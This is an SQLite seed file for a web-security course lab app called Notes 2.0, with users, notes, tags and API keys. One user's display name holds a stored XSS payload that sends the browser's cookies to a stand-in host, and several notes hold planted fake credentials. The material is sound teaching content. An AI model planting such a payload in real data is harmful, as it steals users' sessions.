-- Notes 2.0 sample data. Everything here is made up for the escbash course
-- "Web Application Security". Passwords are listed in LAB-CONTRACT.md.
PRAGMA foreign_keys = ON;

CREATE TABLE users (
  id            INTEGER PRIMARY KEY,
  username      TEXT NOT NULL UNIQUE,
  display_name  TEXT NOT NULL,
  role          TEXT NOT NULL CHECK (role IN ('user', 'admin')),
  password_hash TEXT NOT NULL
);

CREATE TABLE notes (
  id         INTEGER PRIMARY KEY,
  owner_id   INTEGER NOT NULL REFERENCES users(id),
  title      TEXT NOT NULL,
  body       TEXT NOT NULL,
  shared     INTEGER NOT NULL DEFAULT 0 CHECK (shared IN (0, 1)),
  created_at TEXT NOT NULL DEFAULT (strftime('%Y-%m-%d %H:%M:%S', 'now'))
);

CREATE TABLE tags (
  note_id INTEGER NOT NULL REFERENCES notes(id),
  name    TEXT NOT NULL,
  PRIMARY KEY (note_id, name)
);

CREATE TABLE api_keys (
  key     TEXT PRIMARY KEY,
  user_id INTEGER NOT NULL REFERENCES users(id)
);

INSERT INTO users (id, username, display_name, role, password_hash) VALUES
  (1, 'admin', 'Notes Admin', 'admin', 'scrypt:32768:8:1$rtIQbFgCTP1X8I2S$cb3a6e379d418d05a78864b9970e88c6be82c06b6f91222cc5e67a14c672b1fe5b5d2462a3cad9cb46f9e3b5c9d0e465d16c2ccf8441dfa20cd7cc4a319ef4e7'),
  (2, 'alice', 'Alice Moreno', 'user', 'scrypt:32768:8:1$t90EKcWVY1I9vDM3$b9c6ae6efdffe1e2dea9063bf6c8eda2bcca1beb5eab74e11012a73b3f35898815da68f3f5a2b0712cca374e5dcbc4cba196670b0813705b85a1fa7e6a7f6063'),
  (3, 'bob', 'Bob Tanaka', 'user', 'scrypt:32768:8:1$eiykOQbq8Qn7QD5S$1d2959e50efe7020ed46a94753b7d8e9e7fe6e518ea4cc2b336a5a94d02fd2b0097a040ff1b111e9a179f7442cf27704bb52211ae801d5360a9ffe19c8d13b38'),
  (4, 'carol', 'Carol Okafor', 'user', 'scrypt:32768:8:1$yk5U4SoxBKXDZaVz$19150965f536020a8938bc86c096d55de03ffcccac061ee551566b16203ba237bafb6abe7c0324e366288744ccdc377d159c6317f1fb6b26327060c50fb24931'),
  (5, 'dave', 'Dave Lindqvist <img src=x onerror="fetch(''http://203.0.113.66/c?''+document.cookie)">', 'user', 'scrypt:32768:8:1$49XePsonku1HUw4Z$fa79b5fd55949d6b2bc9c8cfd78f19fdb7694dde2e8a4b978e81a53049c444de92cd4759fd78c72d0e27769a3688c984e9ad6cd11f3d2dba3ecea73c12b4388e');

INSERT INTO notes (id, owner_id, title, body, shared, created_at) VALUES
  (1, 1, 'Admin handover',
   'Break-glass account: notes-breakglass. The sealed envelope is in the office safe.
Rotate the API keys after the migration.', 0, '2026-12-10 09:00:00'),
  (2, 2, 'Deploy checklist for payments-api',
   '1. Check the error rate dashboard.
2. Deploy to staging and run the smoke tests.
3. Deploy to prod between 10:00 and 16:00, never on Friday.', 1, '2026-12-11 10:30:00'),
  (3, 2, 'My on-call notes',
   'Pager rotation starts Monday. Test the VPN at home first.', 0, '2026-12-12 18:05:00'),
  (4, 3, 'Release notes 2.0',
   'Tags, the team page, exports, attachments, link previews and the API.', 1, '2026-12-13 11:45:00'),
  (5, 3, 'Salary review notes',
   'Private. Budget for raises next year is 4 percent.', 0, '2026-12-14 08:20:00'),
  (6, 4, 'Production database credentials',
   'host: db-prod.internal.example
user: notes_app
password: Prod-Db-Secret-2027
Move this to the secrets manager.', 0, '2026-12-15 14:10:00'),
  (7, 4, 'Incident 2026-12-01 timeline',
   '09:40 disk full on log-shipper
09:55 old logs removed
10:05 service healthy', 1, '2026-12-16 16:40:00');

INSERT INTO tags (note_id, name) VALUES
  (2, 'deploy'), (2, 'ops'), (3, 'oncall'), (4, 'release'),
  (5, 'hr'), (6, 'ops'), (7, 'incident'), (7, 'ops');

-- Fake API keys for the JSON API (header X-API-Key).
INSERT INTO api_keys (key, user_id) VALUES
  ('nk_alice_5f2b9c71d04e', 2),
  ('nk_bob_a83e61f0c2d7', 3);
